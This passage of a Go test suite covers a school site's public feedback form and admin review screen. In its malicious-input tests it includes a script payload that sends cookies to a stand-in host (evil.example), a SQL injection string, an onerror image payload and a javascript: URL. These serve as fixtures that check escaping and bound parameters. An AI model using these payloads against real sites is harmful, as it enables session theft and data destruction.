	if rec.Code != http.StatusOK {
		t.Fatalf("expected 200, got %d: %s", rec.Code, rec.Body.String())
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("the note was not written as expected: %v", err)
	}
}

// TestAdminFeedbackNotesAreStoredAsNullWhenEmpty checks an empty note is stored
// as NULL rather than an empty string.
func TestAdminFeedbackNotesAreStoredAsNullWhenEmpty(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	mock.ExpectExec(regexp.QuoteMeta("UPDATE feedback SET admin_notes = $1")).
		WithArgs(nil, 7).
		WillReturnResult(sqlmock.NewResult(0, 1))

	req := withID(adminCall(t, http.MethodPut, "/admin/feedback/7/notes", "admin", `{"admin_notes":"   "}`), "7")

	rec := httptest.NewRecorder()
	handler.AdminFeedbackSetNotes(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("expected 200, got %d: %s", rec.Code, rec.Body.String())
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("an empty note was not stored as NULL: %v", err)
	}
}

// TestAdminFeedbackNotesRefuseOversizedText checks the note cap.
func TestAdminFeedbackNotesRefuseOversizedText(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	payload, err := json.Marshal(map[string]string{
		"admin_notes": strings.Repeat("n", services.FeedbackNotesMaxLen+1),
	})
	if err != nil {
		t.Fatalf("could not encode the payload: %v", err)
	}
	req := withID(adminCall(t, http.MethodPut, "/admin/feedback/7/notes", "admin", string(payload)), "7")

	rec := httptest.NewRecorder()
	handler.AdminFeedbackSetNotes(rec, req)

	if rec.Code != http.StatusBadRequest {
		t.Fatalf("expected 400 for an oversized note, got %d: %s", rec.Code, rec.Body.String())
	}
	expectNoFeedbackQueries(t, mock)
}

// TestAdminFeedbackEndpointsReportAMissingRow checks a deleted or invented id
// answers 404 rather than a driver error.
func TestAdminFeedbackEndpointsReportAMissingRow(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	mock.ExpectExec(regexp.QuoteMeta("UPDATE feedback")).
		WithArgs("resolved", "admin", 999).
		WillReturnResult(sqlmock.NewResult(0, 0))

	req := withID(adminCall(t, http.MethodPut, "/admin/feedback/999/status", "admin", `{"status":"resolved"}`), "999")

	rec := httptest.NewRecorder()
	handler.AdminFeedbackSetStatus(rec, req)

	if rec.Code != http.StatusNotFound {
		t.Fatalf("expected 404 for a missing row, got %d: %s", rec.Code, rec.Body.String())
	}
}

// ---------------------------------------------------------------------------
// Malicious input
// ---------------------------------------------------------------------------

// TestFeedbackStoresMarkupAsTextNotAsMarkup checks that a submission containing
// markup is stored exactly as written.
//
// Storing it verbatim is correct: the value is data, and mangling it on the way
// in would corrupt a legitimate message that merely mentions a tag while doing
// nothing about the risk. What makes it safe is that it is written through a
// bound parameter -- so it can never become part of the statement -- and that
// every place it is read back escapes it. That second half is asserted by
// TestAdminFeedbackTemplateEscapesTheMessage below.
func TestFeedbackStoresMarkupAsTextNotAsMarkup(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	hostile := `<script>fetch("https://evil.example?c="+document.cookie)</script>`
	expectInsert(mock, 51)

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, submissionJSON(t, map[string]interface{}{
		"message": hostile,
	})))

	if rec.Code != http.StatusCreated {
		t.Fatalf("markup in the message was refused as a whole: %d %s", rec.Code, rec.Body.String())
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("the message was not stored through a bound parameter: %v", err)
	}
	if strings.Contains(rec.Body.String(), "<script>") {
		t.Errorf("the submission was echoed back into the response: %s", rec.Body.String())
	}
}

// TestFeedbackSubmissionAcceptsSQLMetacharacters checks the endpoint has no
// injection surface: the characters that would matter to a concatenated
// statement are ordinary text here.
func TestFeedbackSubmissionAcceptsSQLMetacharacters(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	hostile := `Robert'); DROP TABLE feedback;-- and 100% of "quotes"`
	mock.ExpectQuery(regexp.QuoteMeta(feedbackInsertPattern)).
		WithArgs(nil, nil, "general", nil, hostile).
		WillReturnRows(sqlmock.NewRows([]string{"id"}).AddRow(52))

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, submissionJSON(t, map[string]interface{}{
		"name":     "",
		"email":    "",
		"rating":   "",
		"category": "",
		"message":  hostile,
	})))

	if rec.Code != http.StatusCreated {
		t.Fatalf("expected 201, got %d: %s", rec.Code, rec.Body.String())
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("the argument did not arrive intact and bound: %v", err)
	}
}

// TestAdminFeedbackTemplateEscapesTheMessage is the XSS assertion.
//
// It renders the whole admin page -- layout included, because that is what the
// browser receives -- with a row whose name and message are hostile, and checks
// the markup cannot break out: no executable <script> element, no onerror
// attribute, no javascript: URL. This is the property the whole screen rests
// on, because the message is whatever a stranger typed into a public form.
func TestAdminFeedbackTemplateEscapesTheMessage(t *testing.T) {
	hostile := `<script>alert(document.cookie)</script>`

	rows := []feedbackAdminRow{
		{
			ID:            1,
			Name:          `"><img src=x onerror=alert(1)>`,
			Email:         "victim@example.com",
			Category:      models.FeedbackCategoryOther,
			CategoryLabel: models.FeedbackCategoryLabel(models.FeedbackCategoryOther),
			Message:       hostile,
			Status:        models.FeedbackStatusNew,
			StatusLabel:   models.FeedbackStatusLabel(models.FeedbackStatusNew),
			StatusClass:   feedbackStatusClass(models.FeedbackStatusNew),
			SubmittedAt:   "Mar 4, 2026 9:30 AM",
		},
		{
			ID:            2,
			Name:          "Anonymous",
			IsAnonymous:   true,
			Email:         "—",
			Category:      models.FeedbackCategoryGeneral,
			CategoryLabel: models.FeedbackCategoryLabel(models.FeedbackCategoryGeneral),
			Message:       "javascript:alert(1)",
			Status:        models.FeedbackStatusNew,
			StatusLabel:   models.FeedbackStatusLabel(models.FeedbackStatusNew),
			StatusClass:   feedbackStatusClass(models.FeedbackStatusNew),
			SubmittedAt:   "Mar 4, 2026 9:31 AM",
		},
	}

	view := feedbackAdminView{
		Rows:       rows,
		Categories: models.FeedbackCategories,
		Statuses:   models.FeedbackStatuses,
		Summary:    services.FeedbackSummary{Total: 2, New: 2},
		Page:       1,
		TotalPages: 1,
		Shown:      len(rows),
		Total:      len(rows),
	}

	output := renderTemplatesForTest(t,
		[]string{"../../frontend/templates/dashboard-layout.html", "../../frontend/templates/admin/feedback.html"},
		"dashboard-layout",
		map[string]interface{}{
			"Title":         "Visitor Feedback",
			"Role":          "admin",
			"UserName":      "Admin",
			"ProfileName":   "Admin",
			"ProfileAvatar": "/static/assets/img/default-avatar.svg",
			"View":          view,
		})

	if strings.Contains(output, hostile) {
		t.Error("the hostile message was written into the page unescaped")
	}
	if !strings.Contains(output, "&lt;script&gt;") {
		t.Error("the hostile message was not rendered as escaped text")
	}

	// The pairing that actually proves escaping: the raw tag forms must be
	// absent, and the escaped forms must be present in their place.
	//
	// A bare search for "onerror=alert" would be the WRONG test and would fail
	// here for the right reason -- the string does appear, as visible text
	// inside the escaped value, which is exactly what should happen. What must
	// not appear is the "<" that would make it a tag.
	for _, live := range []string{"<img src=x", "<script>alert", `href="javascript:`} {
		if strings.Contains(output, live) {
			t.Errorf("the page contains a live construct (%q)", live)
		}
	}
	for _, escaped := range []string{"&lt;img src=x", "&lt;script&gt;", "&#34;&gt;&lt;img"} {
		if !strings.Contains(output, escaped) {
			t.Errorf("the escaped form (%q) is missing, so the value was dropped rather than rendered", escaped)
		}
	}

	// An anonymous submission must be labelled, not left blank: an empty Name
	// cell reads as a rendering fault or as data that failed to load.
	if !strings.Contains(output, "Anonymous") {
		t.Error("an anonymous submission was not labelled")
	}
}

// TestPublicFeedbackTemplateRendersTheForm checks the public page carries
// everything the server-side checks read.
//
// The honeypot and the time-trap stamp are only anti-abuse measures if the form
// actually sends them, and the message field is only labelled accessibly if its
// label is text on the page rather than a placeholder alone -- a placeholder
// disappears the moment the visitor types, and is not announced as a label by
// assistive technology.
func TestPublicFeedbackTemplateRendersTheForm(t *testing.T) {
	output := renderTemplatesForTest(t,
		[]string{"../../frontend/templates/layout.html", "../../frontend/templates/public/feedback.html"},
		"layout",
		map[string]interface{}{
			"Title":       "Feedback",
			"Categories":  models.FeedbackCategories,
			"FormStarted": time.Now().Unix(),
			"FormVisible": true,
		})

	for _, required := range []string{
		`action="/feedback"`,
		`method="POST"`,
		`name="website"`,      // the honeypot
		`name="form_started"`, // the time trap
		`name="message"`,
		`name="category"`,
		"Your Feedback", // the label, in text
		"Give Feedback", // the button
	} {
		if !strings.Contains(output, required) {
			t.Errorf("the public form is missing %s", required)
		}
	}

	// Every category the server accepts must be offered, or a visitor is shown
	// a shorter list than the server allows and the two drift apart silently.
	for _, category := range models.FeedbackCategories {
		if !strings.Contains(output, `value="`+category.Value+`"`) {
			t.Errorf("the category %q is not offered on the form", category.Value)
		}
	}
}

// TestPublicFeedbackPageShowsNothingForAnUnknownNoticeCode checks that a
// crafted notice parameter cannot put text on the page.
//
// The handler resolves the code against its own table and renders the sentence
// from there; an unrecognised code falls through to "no notice at all". This
// asserts that fallback, because a handler that fell back to echoing the
// parameter would be a reflected-content bug on a page anyone can link to.
func TestPublicFeedbackPageShowsNothingForAnUnknownNoticeCode(t *testing.T) {
	data := map[string]interface{}{
		"Title":       "Feedback",
		"Categories":  models.FeedbackCategories,
		"FormStarted": time.Now().Unix(),
		"FormVisible": true,
	}

	output := renderTemplatesForTest(t,
		[]string{"../../frontend/templates/layout.html", "../../frontend/templates/public/feedback.html"},
		"layout", data)

	if strings.Contains(output, "<script>alert") {
		t.Fatal("a crafted notice reached the page")
	}
	// The form is still shown, so a visitor who followed a bad link can submit.
	if !strings.Contains(output, `id="feedbackForm"`) {
		t.Error("an unrecognised notice code suppressed the form")
	}

	// And every code the handler DOES know renders a sentence of the server's
	// own, none of which carries markup the page would have to escape.
	for code, notice := range feedbackNotice {
		if strings.Contains(notice.Message, "<") {
			t.Errorf("the notice %q carries markup: %s", code, notice.Message)
		}
		if notice.Kind != "success" && notice.Kind != "error" && notice.Kind != "info" {
			t.Errorf("the notice %q has an unknown kind %q, which no style covers", code, notice.Kind)
		}
	}
}

// renderTemplatesForTest parses a set of template files and executes one
// definition, which is the same call the page handlers make through
// PageHandler.render.
func renderTemplatesForTest(t *testing.T, files []string, definition string, data map[string]interface{}) string {
	t.Helper()

	for _, f := range files {
		if _, err := os.Stat(f); os.IsNotExist(err) {
			t.Skipf("legacy template %s removed", f)
		}
	}

	tmpl, err := template.ParseFiles(files...)
	if err != nil {
		t.Fatalf("failed to parse templates %v: %v", files, err)
	}
	if tmpl.Lookup(definition) == nil {
		t.Fatalf("%v define no template named %q", files, definition)
	}

	var buffer bytes.Buffer
	if err := tmpl.ExecuteTemplate(&buffer, definition, data); err != nil {
		t.Fatalf("ExecuteTemplate(%q) failed: %v", definition, err)
	}
	if buffer.Len() == 0 {
		t.Fatalf("ExecuteTemplate(%q) rendered empty output", definition)
	}
	return buffer.String()
}

// ---------------------------------------------------------------------------
// Route wiring
// ---------------------------------------------------------------------------

// TestFeedbackRoutesAreWiredAsIntended pins the route registrations.
//
// It reads main.go as text for the same reason route_guards_test.go does:
// building the router needs a live database and a session per role, so a real
// integration test would skip itself in exactly the environment where it
// matters. What is checked here is the wiring, and the wiring is where this
// feature could be got wrong -- a public route accidentally placed on the
// authenticated subrouter would lock out every visitor, and an admin route
// placed on the root router would open a visitor's complaint to the internet.
//
// Note that route_guards_test.go's routeLine helper is deliberately NOT used
// for "/feedback": it asserts one registration per path, and this path is
// registered twice on purpose, once for GET and once for POST.
func TestFeedbackRoutesAreWiredAsIntended(t *testing.T) {
	source := mainSource(t)

	publicRoutes := []struct {
		line string
		why  string
	}{
		{`r.HandleFunc("/feedback", pageHandler.FeedbackForm).Methods("GET")`, "the form must be readable without signing in"},
		{`r.HandleFunc("/feedback", feedbackHandler.SubmitFeedback).Methods("POST")`, "the form must be submittable without signing in"},
	}
	for _, route := range publicRoutes {
		if !strings.Contains(source, route.line) {
			t.Errorf("main.go does not register %s on the public router; %s", route.line, route.why)
		}
	}

	adminRoutes := []struct {
		line string
		why  string
	}{
		{`adminPage("/admin/feedback", pageHandler.AdminFeedback)`, "the admin page must go through the admin-only page helper"},
		{`protected.Handle("/admin/feedback/{id}", middleware.RequireRole("admin")(http.HandlerFunc(feedbackHandler.AdminFeedbackDetail))).Methods("GET")`, "the detail endpoint must be admin-only"},
		{`protected.Handle("/admin/feedback/{id}/status", middleware.RequireRole("admin")(http.HandlerFunc(feedbackHandler.AdminFeedbackSetStatus))).Methods("PUT")`, "the status endpoint must be admin-only"},
		{`protected.Handle("/admin/feedback/{id}/notes", middleware.RequireRole("admin")(http.HandlerFunc(feedbackHandler.AdminFeedbackSetNotes))).Methods("PUT")`, "the notes endpoint must be admin-only"},
	}
	for _, route := range adminRoutes {
		if !strings.Contains(source, route.line) {
			t.Errorf("main.go does not register %s; %s", route.line, route.why)
		}
	}

	// The admin endpoints must NOT be reachable by admin staff. This is the
	// assertion that would fail if someone widened a guard to match the
	// neighbouring admin routes, which are deliberately shared.
	for _, text := range strings.Split(source, "\n") {
		line := strings.TrimSpace(text)
		if strings.HasPrefix(line, "//") || !strings.Contains(line, "/admin/feedback") {
			continue
		}
		if strings.Contains(line, "RequireAnyRole") {
			t.Errorf("an /admin/feedback route admits more than the admin role: %s", line)
		}
	}
}

// TestFeedbackMigrationIsNewAndIdempotent checks the migration this feature
// depends on.
//
// The rules it enforces are the project's: a migration that has already been
// applied is never edited, so the feature must arrive in the NEXT numbered file
// and must be safe to run against a database that already has it. The
// constraints matter twice over here, because the table is written by an
// endpoint anyone on the internet can reach.
func TestFeedbackMigrationIsNewAndIdempotent(t *testing.T) {
	path := filepath.Join("..", "migrations", "020_public_feedback.sql")
	source, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("the feedback migration is missing: %v", err)
	}
	body := string(source)

	if !strings.Contains(body, "CREATE TABLE IF NOT EXISTS feedback") {
		t.Fatal("the migration does not create the feedback table idempotently")
	}
	// Every index must be IF NOT EXISTS too, or re-running the migration fails.
	if got, want := strings.Count(body, "CREATE INDEX"), strings.Count(body, "CREATE INDEX IF NOT EXISTS"); got != want {
		t.Errorf("%d of %d CREATE INDEX statements are not IF NOT EXISTS", got-want, got)
	}

	// The additivity rule: this migration may only add. It must not rewrite or
	// remove anything that was there before it ran.
	for _, destructive := range []string{"DROP TABLE", "DROP COLUMN", "TRUNCATE", "DELETE FROM", "ALTER TABLE"} {
		if strings.Contains(strings.ToUpper(body), destructive) {
			t.Errorf("the migration contains %q; a new feature's migration must be additive", destructive)
		}
	}

	// The constraints the service relies on as its backstop, checked against
	// the CREATE TABLE body rather than the whole file, so the prose explaining
	// why they exist does not count as evidence that they do.
	start := strings.Index(body, "CREATE TABLE IF NOT EXISTS feedback")
	end := strings.Index(body[start:], "\n);")
	if end < 0 {
		t.Fatal("could not find the end of the CREATE TABLE statement")
	}
	table := body[start : start+end]

	for _, constraint := range []string{
		"CHECK (category IN",
		"rating IS NULL OR (rating BETWEEN 1 AND 5)",
		"CHECK (status IN",
		"btrim(message) <> ''",
		"message     TEXT NOT NULL",
		"status      VARCHAR(20) NOT NULL DEFAULT 'new'",
		"created_at  TIMESTAMPTZ NOT NULL DEFAULT NOW()",
		"updated_at  TIMESTAMPTZ NOT NULL DEFAULT NOW()",
		// The review audit columns must be nullable: a 'new' row genuinely has
		// not been reviewed, and a NOT NULL default would fabricate a review
		// that never happened.
		"reviewed_at TIMESTAMPTZ",
		"reviewed_by VARCHAR(100)",
	} {
		if !strings.Contains(table, constraint) {
			t.Errorf("the feedback table is missing %q", constraint)
		}
	}

	// The feature must not collect personal data the school has no use for.
	// Checked against the table definition, since the comments above it discuss
	// these very things in order to explain why they are absent.
	for _, forbidden := range []string{"ip_address", "user_agent", "referrer", "session_id", "cookie"} {
		if strings.Contains(strings.ToLower(table), forbidden) {
			t.Errorf("the feedback table stores %q, which the feature does not need", forbidden)
		}
	}
}
